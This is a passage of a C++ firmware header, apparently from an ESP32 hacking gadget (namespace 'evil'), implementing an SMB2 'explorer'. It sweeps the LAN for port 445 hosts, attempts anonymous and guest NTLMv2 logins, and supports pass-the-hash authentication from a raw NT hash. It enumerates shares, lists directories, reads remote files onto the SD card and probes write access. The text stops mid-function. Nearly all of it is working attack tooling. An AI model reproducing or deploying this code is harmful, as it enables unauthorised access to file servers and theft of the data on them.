#pragma once
// SMB Explorer - DISCOVERY (ARP sweep + 445 probe, host list) AND the full SMB2
// BROWSE, ported from V1 src/smb_discover.h (class Smb2 + smbEnumShares):
//   SELECT host -> connect/negotiate/authenticate (anon then guest NTLMv2) ->
//   srvsvc NetrShareEnum (share list) -> SELECT share -> QUERY_DIRECTORY (ls) ->
//   SELECT file -> READ to SD (/evil/smb/).
// The SMB2 protocol block below is copied byte-for-byte from V1 (only the
// unused spray/write-test/credentialed-login helpers are trimmed). Device-
// agnostic: Display/Nav/Storage/radio only; the Smb2 class talks raw TCP.
#include "../net/arpsweep.h"
#include <Arduino.h>
#include <WiFi.h>
#include <esp_netif.h>
#include <esp_netif_net_stack.h>
#include <esp_random.h>
#include <lwip/etharp.h>
#include <lwip/ip4_addr.h>
#include <mbedtls/md.h>
#include <functional>
#include <vector>
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/storage.h"
#include "../../core/board.h"   // board().input: text mode so a manual IP / login can contain '.' '\\'
#include "../../core/theme.h"
#include "../../core/layout.h"

// ---- SMB2 command constants (V1 verbatim) ----
#define SMB2_NEGOTIATE       0x0000
#define SMB2_SESSION_SETUP   0x0001
#define SMB2_TREE_CONNECT    0x0003
#define SMB2_TREE_DISCONNECT 0x0004
#define SMB2_CREATE          0x0005
#define SMB2_CLOSE           0x0006
#define SMB2_READ            0x0008
#define SMB2_WRITE           0x0009
#define SMB2_QUERY_DIRECTORY 0x000E
#define NT_SUCCESS           0x00000000
#define NT_MORE_PROCESSING   0xC0000016
#define NT_NO_MORE_FILES     0x80000006

namespace evil {
namespace smb2v {

// ============================ byte helpers (V1 verbatim) ====================
static inline void smbPut16(std::vector<uint8_t>& b, uint16_t v){ b.push_back(v&0xff); b.push_back((v>>8)&0xff); }
static inline void smbPut32(std::vector<uint8_t>& b, uint32_t v){ for(int i=0;i<4;i++) b.push_back((v>>(8*i))&0xff); }
static inline void smbPut64(std::vector<uint8_t>& b, uint64_t v){ for(int i=0;i<8;i++) b.push_back((v>>(8*i))&0xff); }
static inline uint16_t smbGet16(const uint8_t* p){ return (uint16_t)p[0] | ((uint16_t)p[1]<<8); }
static inline uint32_t smbGet32(const uint8_t* p){ return (uint32_t)p[0]|((uint32_t)p[1]<<8)|((uint32_t)p[2]<<16)|((uint32_t)p[3]<<24); }
static inline uint64_t smbGet64(const uint8_t* p){ uint64_t v=0; for(int i=0;i<8;i++) v|=((uint64_t)p[i])<<(8*i); return v; }
static void smbAsciiToU16(const char* s, std::vector<uint8_t>& out){ for(; *s; ++s){ out.push_back((uint8_t)*s); out.push_back(0); } }
static String smbU16ToAscii(const uint8_t* p, int lenBytes){ String s; for(int i=0;i+1<lenBytes;i+=2){ uint8_t c=p[i]; s += (c>=32&&c<127)? (char)c : (p[i+1]? '?' : (char)c); } return s; }

// MD4 (RFC1320) for NTLMv2 (V1 verbatim)
static void smbMD4(const uint8_t* msg, size_t len, uint8_t out[16]){
    auto mF=[](uint32_t x,uint32_t y,uint32_t z){return (x&y)|(~x&z);};
    auto mG=[](uint32_t x,uint32_t y,uint32_t z){return (x&y)|(x&z)|(y&z);};
    auto mH=[](uint32_t x,uint32_t y,uint32_t z){return x^y^z;};
    auto ROL=[](uint32_t x,int n){return (x<<n)|(x>>(32-n));};
    uint32_t a0=0x67452301,b0=0xefcdab89,c0=0x98badcfe,d0=0x10325476;
    size_t newLen=((len+8)/64+1)*64;
    std::vector<uint8_t> m(newLen,0); memcpy(m.data(),msg,len); m[len]=0x80;
    uint64_t bits=(uint64_t)len*8; for(int i=0;i<8;i++) m[newLen-8+i]=(bits>>(8*i))&0xff;
    for(size_t off=0; off<newLen; off+=64){
        uint32_t X[16]; for(int i=0;i<16;i++) X[i]=smbGet32(&m[off+i*4]);
        uint32_t A=a0,B=b0,C=c0,D=d0;
        const int s1[4]={3,7,11,19};
        for(int i=0;i<16;i++){int k=i; int s=s1[i%4];
            if(i%4==0)A=ROL(A+mF(B,C,D)+X[k],s);else if(i%4==1)D=ROL(D+mF(A,B,C)+X[k],s);
            else if(i%4==2)C=ROL(C+mF(D,A,B)+X[k],s);else B=ROL(B+mF(C,D,A)+X[k],s);}
        const int o2[16]={0,4,8,12,1,5,9,13,2,6,10,14,3,7,11,15}; const int s2[4]={3,5,9,13};
        for(int i=0;i<16;i++){int k=o2[i]; int s=s2[i%4];
            if(i%4==0)A=ROL(A+mG(B,C,D)+X[k]+0x5a827999,s);else if(i%4==1)D=ROL(D+mG(A,B,C)+X[k]+0x5a827999,s);
            else if(i%4==2)C=ROL(C+mG(D,A,B)+X[k]+0x5a827999,s);else B=ROL(B+mG(C,D,A)+X[k]+0x5a827999,s);}
        const int o3[16]={0,8,4,12,2,10,6,14,1,9,5,13,3,11,7,15}; const int s3[4]={3,9,11,15};
        for(int i=0;i<16;i++){int k=o3[i]; int s=s3[i%4];
            if(i%4==0)A=ROL(A+mH(B,C,D)+X[k]+0x6ed9eba1,s);else if(i%4==1)D=ROL(D+mH(A,B,C)+X[k]+0x6ed9eba1,s);
            else if(i%4==2)C=ROL(C+mH(D,A,B)+X[k]+0x6ed9eba1,s);else B=ROL(B+mH(C,D,A)+X[k]+0x6ed9eba1,s);}
        a0+=A;b0+=B;c0+=C;d0+=D;
    }
    uint32_t v[4]={a0,b0,c0,d0}; for(int i=0;i<4;i++) for(int j=0;j<4;j++) out[i*4+j]=(v[i]>>(8*j))&0xff;
}
static void smbHmacMd5(const uint8_t* key,size_t klen,const uint8_t* data,size_t dlen,uint8_t out[16]){
    mbedtls_md_hmac(mbedtls_md_info_from_type(MBEDTLS_MD_MD5),key,klen,data,dlen,out);
}
static void smbHmacSha256(const uint8_t* key,size_t klen,const uint8_t* data,size_t dlen,uint8_t out[32]){
    mbedtls_md_hmac(mbedtls_md_info_from_type(MBEDTLS_MD_SHA256),key,klen,data,dlen,out);
}

struct SmbEntry { String name; bool isDir; uint64_t size; };

static void smbWifiAwake(bool on){
    static int refs=0; static bool prev=false;
    if(on){ if(refs++==0){ prev=WiFi.getSleep(); WiFi.setSleep(false); } }
    else  { if(refs>0 && --refs==0){ WiFi.setSleep(prev); } }
}

class Smb2 {
public:
    WiFiClient cli;
    bool awakeHeld=false;
    uint64_t sessionId=0, msgId=0;
    uint32_t treeId=0;
    IPAddress host;
    String lastError;
    uint32_t lastStatus=0;
    bool authMode_guest=false;
    String authUser;            // set when a credentialed login succeeds ("" otherwise)
    String targetName, targetDomain;
    bool    signingRequired=false, signActive=false, haveSessionKey=false;
    uint8_t sessionKey[16];
    uint64_t lastMsgId=0;
    uint16_t dialect=0;

    bool connect(IPAddress ip, uint16_t port=445, uint32_t toMs=4000){
        host=ip; cli.setTimeout(6);
        if(!cli.connect(ip,port)){ lastError="tcp connect fail"; return false; }
        cli.setNoDelay(true);
        if(!awakeHeld){ smbWifiAwake(true); awakeHeld=true; }
        (void)toMs; return true;
    }
    void close(){ if(cli.connected()) cli.stop(); sessionId=0; treeId=0;
        if(awakeHeld){ smbWifiAwake(false); awakeHeld=false; } }
    ~Smb2(){ if(awakeHeld){ smbWifiAwake(false); awakeHeld=false; } }

    bool send(uint16_t cmd, const std::vector<uint8_t>& body, uint16_t creditReq=1, uint16_t creditCharge=0){
        std::vector<uint8_t> h; h.reserve(64+body.size());
        uint8_t id[4]={0xFE,'S','M','B'}; for(int i=0;i<4;i++) h.push_back(id[i]);
        smbPut16(h,64); smbPut16(h,creditCharge);
        smbPut32(h,0);
        smbPut16(h,cmd); smbPut16(h,creditReq);
        smbPut32(h, signActive ? 0x00000008u : 0u);
        smbPut32(h,0);
        lastMsgId=msgId; smbPut64(h,msgId++);
        smbPut32(h,0);
        smbPut32(h,treeId);
        smbPut64(h,sessionId);
        for(int i=0;i<16;i++) h.push_back(0);
        for(size_t i=0;i<body.size();i++) h.push_back(body[i]);
        if(signActive && haveSessionKey){
            uint8_t mac[32]; smbHmacSha256(sessionKey,16,h.data(),h.size(),mac);
            for(int i=0;i<16;i++) h[48+i]=mac[i];
        }
        uint8_t pre[4]={0,(uint8_t)((h.size()>>16)&0xff),(uint8_t)((h.size()>>8)&0xff),(uint8_t)(h.size()&0xff)};
        if(cli.write(pre,4)!=4) return false;
        size_t off=0; while(off<h.size()){ int w=cli.write(h.data()+off,h.size()-off); if(w<=0) return false; off+=w; }
        return true;
    }
    bool readN(uint8_t* buf,size_t n,uint32_t toMs){
        size_t got=0; uint32_t t0=millis();
        while(got<n){
            if(!cli.connected()&&cli.available()==0) return false;
            int a=cli.available();
            if(a>0){ int r=cli.read(buf+got,n-got); if(r>0){got+=r; t0=millis();} }
            else { if(millis()-t0>toMs) return false; delay(1); }
        }
        return true;
    }
    uint32_t recv(std::vector<uint8_t>& rx, uint32_t toMs=6000){
        uint8_t pre[4]; if(!readN(pre,4,toMs)) return 0xFFFFFFFF;
        uint32_t len=((uint32_t)pre[1]<<16)|((uint32_t)pre[2]<<8)|pre[3];
        if(len<64||len>262144){ return 0xFFFFFFFF; }
        try { rx.assign(len,0); } catch(...) { lastError="recv oom "+String(len); return 0xFFFFFFFF; }
        if(!readN(rx.data(),len,toMs)) return 0xFFFFFFFF;
        if(rx[0]!=0xFE) return 0xFFFFFFFF;
        lastStatus=smbGet32(&rx[8]); return lastStatus;
    }

    bool negotiate(){
        std::vector<uint8_t> b;
        smbPut16(b,36); smbPut16(b,2); smbPut16(b,1); smbPut16(b,0);
        smbPut32(b,0);
        uint8_t guid[16]; esp_fill_random(guid,16); for(int i=0;i<16;i++) b.push_back(guid[i]);
        smbPut64(b,0);
        smbPut16(b,0x0202); smbPut16(b,0x0210);
        if(!send(SMB2_NEGOTIATE,b)){ lastError="neg send"; return false; }
        std::vector<uint8_t> rx; uint32_t st=recv(rx);
        if(st!=NT_SUCCESS){ lastError="neg status "+String(st,HEX); return false; }
        if(rx.size()>=64+6) dialect=smbGet16(&rx[64+4]);
        if(rx.size()>=64+4){ uint16_t secMode=smbGet16(&rx[64+2]); signingRequired=(secMode & 0x0002)!=0; }
        return true;
    }

    void ntlmType1(std::vector<uint8_t>& t){
        const char* sig="NTLMSSP"; for(int i=0;i<7;i++) t.push_back(sig[i]); t.push_back(0);
        smbPut32(t,1); smbPut32(t,0x00088207);
        smbPut16(t,0); smbPut16(t,0); smbPut32(t,0);
        smbPut16(t,0); smbPut16(t,0); smbPut32(t,0);
    }
    uint64_t ntlmTimestamp(const std::vector<uint8_t>& ti){
        size_t i=0;
        while(i+4<=ti.size()){
            uint16_t id=ti[i]|(ti[i+1]<<8); uint16_t len=ti[i+2]|(ti[i+3]<<8); i+=4;
            if(id==0) break;
            if(id==7 && len>=8 && i+8<=ti.size()){ uint64_t t=0; for(int k=0;k<8;k++) t|=((uint64_t)ti[i+k])<<(8*k); return t; }
            i+=len;
        }
        return 0;
    }
    String ntlmAvString(const std::vector<uint8_t>& ti, uint16_t wantId){
        size_t i=0;
        while(i+4<=ti.size()){
            uint16_t id=ti[i]|(ti[i+1]<<8); uint16_t len=ti[i+2]|(ti[i+3]<<8); i+=4;
            if(id==0) break;
            if(id==wantId && i+len<=ti.size()) return smbU16ToAscii(&ti[i],len);
            i+=len;
        }
        return "";
    }
    void parseTargetInfo(const std::vector<uint8_t>& ti){
        String dh=ntlmAvString(ti,3), nh=ntlmAvString(ti,1);
        String dd=ntlmAvString(ti,4), nd=ntlmAvString(ti,2);
        targetName   = dh.length()? dh : nh;
        targetDomain = dd.length()? dd : nd;
    }
    bool ntlmType2(const uint8_t* p,int len,uint8_t challenge[8],std::vector<uint8_t>& targetInfo){
        if(len<48) return false;
        memcpy(challenge,p+24,8);
        uint16_t tiLen=smbGet16(p+40); uint32_t tiOff=smbGet32(p+44);
        if((uint64_t)tiOff+tiLen<= (uint32_t)len){ targetInfo.assign(p+tiOff,p+tiOff+tiLen); }   // uint64: no wrap
        return true;
    }
    void ntlmType3Anon(std::vector<uint8_t>& t){
        const char* sig="NTLMSSP"; for(int i=0;i<7;i++) t.push_back(sig[i]); t.push_back(0);
        smbPut32(t,3);
        uint32_t payload=64;
        smbPut16(t,1); smbPut16(t,1); smbPut32(t,payload);
        smbPut16(t,0); smbPut16(t,0); smbPut32(t,payload+1);
        smbPut16(t,0); smbPut16(t,0); smbPut32(t,payload+1);
        smbPut16(t,0); smbPut16(t,0); smbPut32(t,payload+1);
        smbPut16(t,0); smbPut16(t,0); smbPut32(t,payload+1);
        smbPut16(t,0); smbPut16(t,0); smbPut32(t,payload+1);
        smbPut32(t,0x00088207|0x00000800);
        t.push_back(0);
    }
    void ntlmType3Guest(const uint8_t challenge[8],std::vector<uint8_t>& targetInfo,std::vector<uint8_t>& t){
        uint8_t nthash[16]; smbMD4((const uint8_t*)"",0,nthash);
        std::vector<uint8_t> up; smbAsciiToU16("GUEST",up);
        uint8_t respKey[16]; smbHmacMd5(nthash,16,up.data(),up.size(),respKey);
        std::vector<uint8_t> temp; temp.push_back(1);temp.push_back(1);for(int i=0;i<6;i++)temp.push_back(0);
        smbPut64(temp, ntlmTimestamp(targetInfo));
        uint8_t cc[8]; esp_fill_random(cc,8); for(int i=0;i<8;i++) temp.push_back(cc[i]);
        smbPut32(temp,0); for(size_t i=0;i<targetInfo.size();i++) temp.push_back(targetInfo[i]); smbPut32(temp,0);
        std::vector<uint8_t> in; for(int i=0;i<8;i++) in.push_back(challenge[i]); for(auto c:temp) in.push_back(c);
        uint8_t proof[16]; smbHmacMd5(respKey,16,in.data(),in.size(),proof);
        smbHmacMd5(respKey,16,proof,16,sessionKey); haveSessionKey=true;
        std::vector<uint8_t> ntResp; for(int i=0;i<16;i++) ntResp.push_back(proof[i]); for(auto c:temp) ntResp.push_back(c);
        std::vector<uint8_t> lin; for(int i=0;i<8;i++) lin.push_back(challenge[i]); for(int i=0;i<8;i++) lin.push_back(cc[i]);
        uint8_t lm[16]; smbHmacMd5(respKey,16,lin.data(),lin.size(),lm);
        std::vector<uint8_t> lmResp; for(int i=0;i<16;i++) lmResp.push_back(lm[i]); for(int i=0;i<8;i++) lmResp.push_back(cc[i]);
        std::vector<uint8_t> userU; smbAsciiToU16("guest",userU);
        const char* sig="NTLMSSP"; for(int i=0;i<7;i++) t.push_back(sig[i]); t.push_back(0); smbPut32(t,3);
        uint32_t off=64;
        uint32_t lmOff=off; off+=lmResp.size();
        uint32_t ntOff=off; off+=ntResp.size();
        uint32_t domOff=off;
        uint32_t usrOff=off; off+=userU.size();
        uint32_t wsOff=off;
        uint32_t skOff=off;
        smbPut16(t,lmResp.size()); smbPut16(t,lmResp.size()); smbPut32(t,lmOff);
        smbPut16(t,ntResp.size()); smbPut16(t,ntResp.size()); smbPut32(t,ntOff);
        smbPut16(t,0); smbPut16(t,0); smbPut32(t,domOff);
        smbPut16(t,userU.size()); smbPut16(t,userU.size()); smbPut32(t,usrOff);
        smbPut16(t,0); smbPut16(t,0); smbPut32(t,wsOff);
        smbPut16(t,0); smbPut16(t,0); smbPut32(t,skOff);
        smbPut32(t,0x00088207);
        for(auto c:lmResp) t.push_back(c);
        for(auto c:ntResp) t.push_back(c);
        for(auto c:userU) t.push_back(c);
    }
    // credentialed Type3 (NTLMv2 with a real user/password/domain), V1 verbatim.
    void ntlmType3User(const String& user,const String& pass,const String& domain,
                       const uint8_t challenge[8],std::vector<uint8_t>& targetInfo,std::vector<uint8_t>& t){
        std::vector<uint8_t> pwU; smbAsciiToU16(pass.c_str(),pwU);
        uint8_t nthash[16]; smbMD4(pwU.data(),pwU.size(),nthash);
        ntlmType3WithHash(user,nthash,domain,challenge,targetInfo,t);
    }
    // same, given the NT hash directly (pass-the-hash). nthash = MD4(UTF16(pass)).
    void ntlmType3WithHash(const String& user,const uint8_t nthash[16],const String& domain,
                       const uint8_t challenge[8],std::vector<uint8_t>& targetInfo,std::vector<uint8_t>& t){
        String uu=user; uu.toUpperCase();
        std::vector<uint8_t> idU; smbAsciiToU16(uu.c_str(),idU);
        { std::vector<uint8_t> dU; smbAsciiToU16(domain.c_str(),dU); for(auto c:dU) idU.push_back(c); }
        uint8_t respKey[16]; smbHmacMd5(nthash,16,idU.data(),idU.size(),respKey);
        std::vector<uint8_t> temp; temp.push_back(1);temp.push_back(1);for(int i=0;i<6;i++)temp.push_back(0);
        smbPut64(temp, ntlmTimestamp(targetInfo));
        uint8_t cc[8]; esp_fill_random(cc,8); for(int i=0;i<8;i++) temp.push_back(cc[i]);
        smbPut32(temp,0); for(size_t i=0;i<targetInfo.size();i++) temp.push_back(targetInfo[i]); smbPut32(temp,0);
        std::vector<uint8_t> in; for(int i=0;i<8;i++) in.push_back(challenge[i]); for(auto c:temp) in.push_back(c);
        uint8_t proof[16]; smbHmacMd5(respKey,16,in.data(),in.size(),proof);
        smbHmacMd5(respKey,16,proof,16,sessionKey); haveSessionKey=true;
        std::vector<uint8_t> ntResp; for(int i=0;i<16;i++) ntResp.push_back(proof[i]); for(auto c:temp) ntResp.push_back(c);
        std::vector<uint8_t> lin; for(int i=0;i<8;i++) lin.push_back(challenge[i]); for(int i=0;i<8;i++) lin.push_back(cc[i]);
        uint8_t lm[16]; smbHmacMd5(respKey,16,lin.data(),lin.size(),lm);
        std::vector<uint8_t> lmResp; for(int i=0;i<16;i++) lmResp.push_back(lm[i]); for(int i=0;i<8;i++) lmResp.push_back(cc[i]);
        std::vector<uint8_t> userU; smbAsciiToU16(user.c_str(),userU);
        std::vector<uint8_t> domU;  smbAsciiToU16(domain.c_str(),domU);
        const char* sig="NTLMSSP"; for(int i=0;i<7;i++) t.push_back(sig[i]); t.push_back(0); smbPut32(t,3);
        uint32_t off=64;
        uint32_t lmOff=off; off+=lmResp.size();
        uint32_t ntOff=off; off+=ntResp.size();
        uint32_t domOff=off; off+=domU.size();
        uint32_t usrOff=off; off+=userU.size();
        uint32_t wsOff=off;
        uint32_t skOff=off;
        smbPut16(t,lmResp.size()); smbPut16(t,lmResp.size()); smbPut32(t,lmOff);
        smbPut16(t,ntResp.size()); smbPut16(t,ntResp.size()); smbPut32(t,ntOff);
        smbPut16(t,domU.size());   smbPut16(t,domU.size());   smbPut32(t,domOff);
        smbPut16(t,userU.size());  smbPut16(t,userU.size());  smbPut32(t,usrOff);
        smbPut16(t,0); smbPut16(t,0); smbPut32(t,wsOff);
        smbPut16(t,0); smbPut16(t,0); smbPut32(t,skOff);
        smbPut32(t,0x00088207);
        for(auto c:lmResp) t.push_back(c);
        for(auto c:ntResp) t.push_back(c);
        for(auto c:domU)   t.push_back(c);
        for(auto c:userU)  t.push_back(c);
    }
    // establish a NEW session authenticated with a real user/password (NTLMv2).
    bool authenticateUser(const String& userIn, const String& pass){ return loginNtlm(userIn, pass, nullptr); }
    // pass-the-hash: authenticate with the NT hash (32 hex) instead of a password.
    bool authenticateHash(const String& userIn, const String& ntHashHex){
        String h=ntHashHex; h.trim();
        if(h.length()!=32){ lastError="NT hash must be 32 hex"; return false; }
        uint8_t nth[16];
        for(int i=0;i<16;i++){
            auto hx=[&](char c)->int{ if(c>='0'&&c<='9')return c-'0'; c|=0x20; if(c>='a'&&c<='f')return c-'a'+10; return -1; };
            int hi=hx(h[i*2]), lo=hx(h[i*2+1]); if(hi<0||lo<0){ lastError="NT hash not hex"; return false; }
            nth[i]=(uint8_t)((hi<<4)|lo);
        }
        return loginNtlm(userIn, "", nth);
    }
    // shared NTLMv2 login. nthash!=nullptr => pass-the-hash; else derive from pass.
    bool loginNtlm(const String& userIn, const String& pass, const uint8_t* nthash){
        String user=userIn, domain="";
        int bs=user.indexOf('\\'); if(bs>=0){ domain=user.substring(0,bs); user=user.substring(bs+1); }
        sessionId=0; signActive=false; haveSessionKey=false;
        std::vector<uint8_t> t1; ntlmType1(t1);
        auto buildSS=[&](const std::vector<uint8_t>& sec){
            std::vector<uint8_t> b; smbPut16(b,25); b.push_back(0); b.push_back(1);
            smbPut32(b,0); smbPut32(b,0); smbPut16(b,0x58); smbPut16(b,sec.size());
            smbPut64(b,0); for(auto c:sec) b.push_back(c); return b;
        };
        if(!send(SMB2_SESSION_SETUP,buildSS(t1))){ lastError="login ss1 send"; return false; }
        std::vector<uint8_t> rx; uint32_t st=recv(rx);
        if(st!=NT_MORE_PROCESSING){ lastError="login ss1 st "+String(st,HEX); return false; }
        if(rx.size()<64+8){ lastError="login ss1 short"; return false; }   // guard rx[64+4..64+7] secbuf fields (recv only guarantees >=64)
        sessionId=smbGet64(&rx[40]);
        uint16_t sbOff=smbGet16(&rx[64+4]); uint16_t sbLen=smbGet16(&rx[64+6]);
        if((uint32_t)sbOff+sbLen>rx.size()){ lastError="login secbuf"; return false; }
        uint8_t challenge[8]; std::vector<uint8_t> targetInfo;
        ntlmType2(&rx[sbOff],sbLen,challenge,targetInfo);
        parseTargetInfo(targetInfo);
        std::vector<uint8_t> t3;
        if(nthash) ntlmType3WithHash(user,nthash,domain,challenge,targetInfo,t3);
        else       ntlmType3User(user,pass,domain,challenge,targetInfo,t3);
        if(signingRequired && haveSessionKey) signActive=true;
        if(!send(SMB2_SESSION_SETUP,buildSS(t3))){ lastError="login ss2 send"; return false; }
        std::vector<uint8_t> rx2; uint32_t st2=recv(rx2);
        if(st2!=NT_SUCCESS){ signActive=false; lastError="login ss2 st "+String(st2,HEX); return false; }
        if(rx2.size()<64+4){ signActive=false; lastError="login ss2 short"; return false; }   // guard rx2[64+2..64+3] flags
        uint16_t sflags=smbGet16(&rx2[64+2]);
        if(sflags & 0x1){ signActive=false; lastError="server granted guest, not "+userIn; return false; }
        authMode_guest=false; authUser=userIn; return true;
    }

    bool sessionSetupWith(const std::vector<uint8_t>& token1, bool guest){
        signActive=false; haveSessionKey=false;
        auto buildSS=[&](const std::vector<uint8_t>& sec){
            std::vector<uint8_t> b; smbPut16(b,25); b.push_back(0); b.push_back(1);
            smbPut32(b,0); smbPut32(b,0);
            smbPut16(b,0x58); smbPut16(b,sec.size());
            smbPut64(b,0);
            for(auto c:sec) b.push_back(c);
            return b;
        };
        if(!send(SMB2_SESSION_SETUP,buildSS(token1))){ lastError="ss1 send"; return false; }
        std::vector<uint8_t> rx; uint32_t st=recv(rx);
        if(st!=NT_MORE_PROCESSING){ lastError="ss1 status "+String(st,HEX); return false; }
        if(rx.size()<64+8){ lastError="ss1 short"; return false; }   // guard rx[64+4..64+7] secbuf fields
        sessionId=smbGet64(&rx[40]);
        uint16_t sbOff=smbGet16(&rx[64+4]); uint16_t sbLen=smbGet16(&rx[64+6]);
        if((uint32_t)sbOff+sbLen>rx.size()){ lastError="ss1 secbuf"; return false; }
        uint8_t challenge[8]; std::vector<uint8_t> targetInfo;
        ntlmType2(&rx[sbOff],sbLen,challenge,targetInfo);
        parseTargetInfo(targetInfo);
        std::vector<uint8_t> t3;
        if(guest) ntlmType3Guest(challenge,targetInfo,t3); else ntlmType3Anon(t3);
        if(signingRequired && haveSessionKey) signActive=true;
        if(!send(SMB2_SESSION_SETUP,buildSS(t3))){ lastError="ss2 send"; return false; }
        std::vector<uint8_t> rx2; uint32_t st2=recv(rx2);
        if(st2!=NT_SUCCESS){ signActive=false; lastError="ss2 status "+String(st2,HEX); return false; }
        return true;
    }
    bool authenticate(){
        std::vector<uint8_t> t1; ntlmType1(t1);
        if(sessionSetupWith(t1,false)){ authMode_guest=false; return true; }
        sessionId=0;
        std::vector<uint8_t> t1b; ntlmType1(t1b);
        if(sessionSetupWith(t1b,true)){ authMode_guest=true; return true; }
        return false;
    }

    bool treeConnect(const String& share){
        String path="\\\\"+host.toString()+"\\"+share;
        std::vector<uint8_t> u; smbAsciiToU16(path.c_str(),u);
        std::vector<uint8_t> b; smbPut16(b,9); smbPut16(b,0);
        smbPut16(b,0x48); smbPut16(b,u.size());
        for(auto c:u) b.push_back(c);
        treeId=0;
        if(!send(SMB2_TREE_CONNECT,b)){ lastError="tc send"; return false; }
        std::vector<uint8_t> rx; uint32_t st=recv(rx);
        if(st!=NT_SUCCESS){ lastError="tc status "+String(st,HEX); return false; }
        treeId=smbGet32(&rx[36]);
        return true;
    }
    void treeDisconnect(){ std::vector<uint8_t> b; smbPut16(b,4); smbPut16(b,0); send(SMB2_TREE_DISCONNECT,b); std::vector<uint8_t> rx; recv(rx); treeId=0; }

    bool create(const String& name, bool wantDir, uint8_t fileId[16], uint64_t* sizeOut=nullptr, uint32_t accessOverride=0){
        std::vector<uint8_t> u; smbAsciiToU16(name.c_str(),u);
        std::vector<uint8_t> b; smbPut16(b,57); b.push_back(0); b.push_back(0);
        smbPut32(b,2);
        smbPut64(b,0); smbPut64(b,0);
        uint32_t access = accessOverride ? accessOverride : (wantDir ? 0x00100081 : 0x00120089);
        smbPut32(b,access);
        smbPut32(b,0);
        smbPut32(b,7);
        smbPut32(b,1);
        smbPut32(b, wantDir?0x01:0x40);
        smbPut16(b,0x78);
        smbPut16(b,u.size());
        smbPut32(b,0); smbPut32(b,0);
        for(auto c:u) b.push_back(c);
        if(u.empty()) b.push_back(0);
        if(!send(SMB2_CREATE,b)){ lastError="create send"; return false; }
        std::vector<uint8_t> rx; uint32_t st=recv(rx);
        if(st!=NT_SUCCESS){ lastError="create "+name+" st "+String(st,HEX); return false; }
        if(rx.size()<64+80){ lastError="create resp short"; return false; }
        memcpy(fileId,&rx[64+64],16);
        if(sizeOut) *sizeOut=smbGet64(&rx[64+48]);
        return true;
    }
    void closeFid(const uint8_t fileId[16]){
        std::vector<uint8_t> b; smbPut16(b,24); smbPut16(b,0); smbPut32(b,0);
        for(int i=0;i<16;i++) b.push_back(fileId[i]);
        send(SMB2_CLOSE,b); std::vector<uint8_t> rx; recv(rx);
    }

    static const size_t LISTDIR_MAX=1000;
    bool listDir(const String& path, std::vector<SmbEntry>& out){
        uint8_t fid[16];
        if(!create(path,true,fid,nullptr)) return false;
        bool first=true, ok=true, capped=false;
      try {
        while(true){
            std::vector<uint8_t> star; smbAsciiToU16("*",star);
            std::vector<uint8_t> b; smbPut16(b,33);
            b.push_back(1);
            b.push_back(first?1:0);
            smbPut32(b,0);
            for(int i=0;i<16;i++) b.push_back(fid[i]);
            smbPut16(b,0x60);
            smbPut16(b,star.size());
            smbPut32(b,16384);
            for(auto c:star) b.push_back(c);
            first=false;
            if(!send(SMB2_QUERY_DIRECTORY,b)){ ok=false; break; }
            std::vector<uint8_t> rx; uint32_t st=recv(rx);
            if(st==NT_NO_MORE_FILES) break;
            if(st!=NT_SUCCESS){ if(out.empty()) ok=false; break; }
            if(rx.size()<72){ break; }   // recv only guarantees >=64; off/len live at [66]/[68..71] -> OOB read on a short reply
            uint16_t off=smbGet16(&rx[64+2]); uint32_t len=smbGet32(&rx[64+4]);
            if((uint64_t)off+len>rx.size()) break;
            const uint8_t* p=&rx[off]; uint32_t pos=0;
            while(pos+64<=len){                      // entry fixed header (e+0..e+63) must be in-region
                const uint8_t* e=p+pos;
                uint32_t next=smbGet32(e+0);
                uint64_t eof=smbGet64(e+40);
                uint32_t attr=smbGet32(e+56);
                uint32_t nameLen=smbGet32(e+60);
                if(pos+64+(uint64_t)nameLen>len) break;   // server-controlled nameLen must not read past the region (~64KB OOB)
                String nm=smbU16ToAscii(e+64,nameLen);
                if(nm!="."&&nm!=".."){
                    SmbEntry se; se.name=nm; se.isDir=(attr&0x10)!=0; se.size=eof; out.push_back(se);
                    if(out.size()>=LISTDIR_MAX){ capped=true; break; }
                }
                if(next==0) break;
                uint64_t npos=(uint64_t)pos+next;        // forward-progress: offset must strictly increase and stay in-region (stops next-cycle hang)
                if(npos<=pos || npos>len) break;
                pos=(uint32_t)npos;
            }
            if(capped) break;
        }
      } catch(...) { lastError="listDir oom"; }
        closeFid(fid);
        return ok;
    }

    int readChunk(const uint8_t fid[16], uint64_t offset, uint32_t len, uint8_t* dst){
        std::vector<uint8_t> b; smbPut16(b,49); b.push_back(0); b.push_back(0);
        smbPut32(b,len); smbPut64(b,offset);
        for(int i=0;i<16;i++) b.push_back(fid[i]);
        smbPut32(b,0); smbPut32(b,0); smbPut32(b,0);
        smbPut16(b,0); smbPut16(b,0); b.push_back(0);
        if(!send(SMB2_READ,b)){ lastError="read send"; return -1; }
        std::vector<uint8_t> rx; uint32_t st=recv(rx,8000);
        if(st!=NT_SUCCESS){ if(st==0x80000005) return 0; lastError="read st "+String(st,HEX); return -1; }
        if(rx.size()<72){ lastError="read short"; return -1; }   // recv only guarantees >=64; DataOffset[66]/DataLength[68..71] -> OOB read on a short reply
        uint8_t dOff=rx[64+2]; uint32_t dLen=smbGet32(&rx[64+4]);
        if((uint32_t)dOff+dLen>rx.size()) return -1;
        if(dLen>len) dLen=len;   // never write more than the caller requested (dst is len-sized)
        memcpy(dst,&rx[dOff],dLen); return (int)dLen;
    }

    // write-access probe: CREATE a temp file (FILE_CREATE + DELETE_ON_CLOSE), V1.
    bool testWrite(const String& dirPath){
        String name = dirPath.length()? (dirPath+"\\") : "";
        char rnd[16]; snprintf(rnd,sizeof rnd,"~wt%06u.tmp",(unsigned)(esp_random()%1000000u));
        name += rnd;
        std::vector<uint8_t> u; smbAsciiToU16(name.c_str(),u);
        std::vector<uint8_t> b; smbPut16(b,57); b.push_back(0); b.push_back(0);
        smbPut32(b,2);
        smbPut64(b,0); smbPut64(b,0);
        smbPut32(b, 0x00000002u | 0x00010000u);
        smbPut32(b,0);
        smbPut32(b,7);
        smbPut32(b,2);
        smbPut32(b, 0x40u | 0x1000u);
        smbPut16(b,0x78); smbPut16(b,u.size());
        smbPut32(b,0); smbPut32(b,0);
        for(auto c:u) b.push_back(c);
        if(!send(SMB2_CREATE,b)){ lastError="wtest send"; return false; }
        std::vector<uint8_t> rx; uint32_t st=recv(rx);
        if(st!=NT_SUCCESS){ lastError="wtest st "+String(st,HEX); return false; }
        if(rx.size()>=64+80){ uint8_t fid[16]; memcpy(fid,&rx[64+64],16); closeFid(fid); }
